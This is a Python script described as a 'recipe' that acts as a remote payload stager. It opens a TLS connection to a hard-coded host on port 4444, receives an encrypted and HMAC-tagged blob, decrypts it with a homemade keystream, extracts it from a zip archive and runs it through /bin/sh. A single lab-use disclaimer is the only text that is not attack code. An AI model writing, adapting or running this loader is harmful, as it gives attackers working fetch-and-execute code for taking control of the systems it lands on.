#!/usr/bin/env python3
# heaphasteus recipe
# language: python (3.8+)
# execution: subprocess - subprocess
# encryption: stream-hmac - HMAC-SHA256 stream + tag
# transport: ssl-socket - ssl over socket
# packaging: zip - zipfile / zipapp
# For authorized testing and lab use only.

import hashlib
import hmac
import io
import socket
import ssl
import subprocess
import zipfile

HOST = '10.0.0.5'
PORT = 4444
PAYLOAD = 'id'.encode("utf-8")

def receive():
    ctx = ssl.create_default_context()
    raw = socket.create_connection((HOST, PORT))
    with ctx.wrap_socket(raw, server_hostname=HOST) as sock:
        chunks = []
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            chunks.append(chunk)
    return b"".join(chunks)

KEY = 'CHANGE_ME_32_BYTES____________'.encode("utf-8")

def _keystream(key, nonce, length):
    out = bytearray()
    counter = 0
    while len(out) < length:
        block = hmac.new(key, nonce + counter.to_bytes(8, "big"), hashlib.sha256).digest()
        out.extend(block)
        counter += 1
    return bytes(out[:length])

def decrypt(blob):
    nonce, tag, ciphertext = blob[:16], blob[16:48], blob[48:]
    expected = hmac.new(KEY, nonce + ciphertext, hashlib.sha256).digest()
    if not hmac.compare_digest(tag, expected):
        raise SystemExit("bad authentication tag")
    stream = _keystream(KEY, nonce, len(ciphertext))
    return bytes(a ^ b for a, b in zip(ciphertext, stream))

def unpack(blob):
    with zipfile.ZipFile(io.BytesIO(blob)) as archive:
        return archive.read("payload")

def execute(data):
    subprocess.run(["/bin/sh", "-c", data.decode(errors="replace")], check=False)

if __name__ == "__main__":
    execute(unpack(decrypt(receive())))
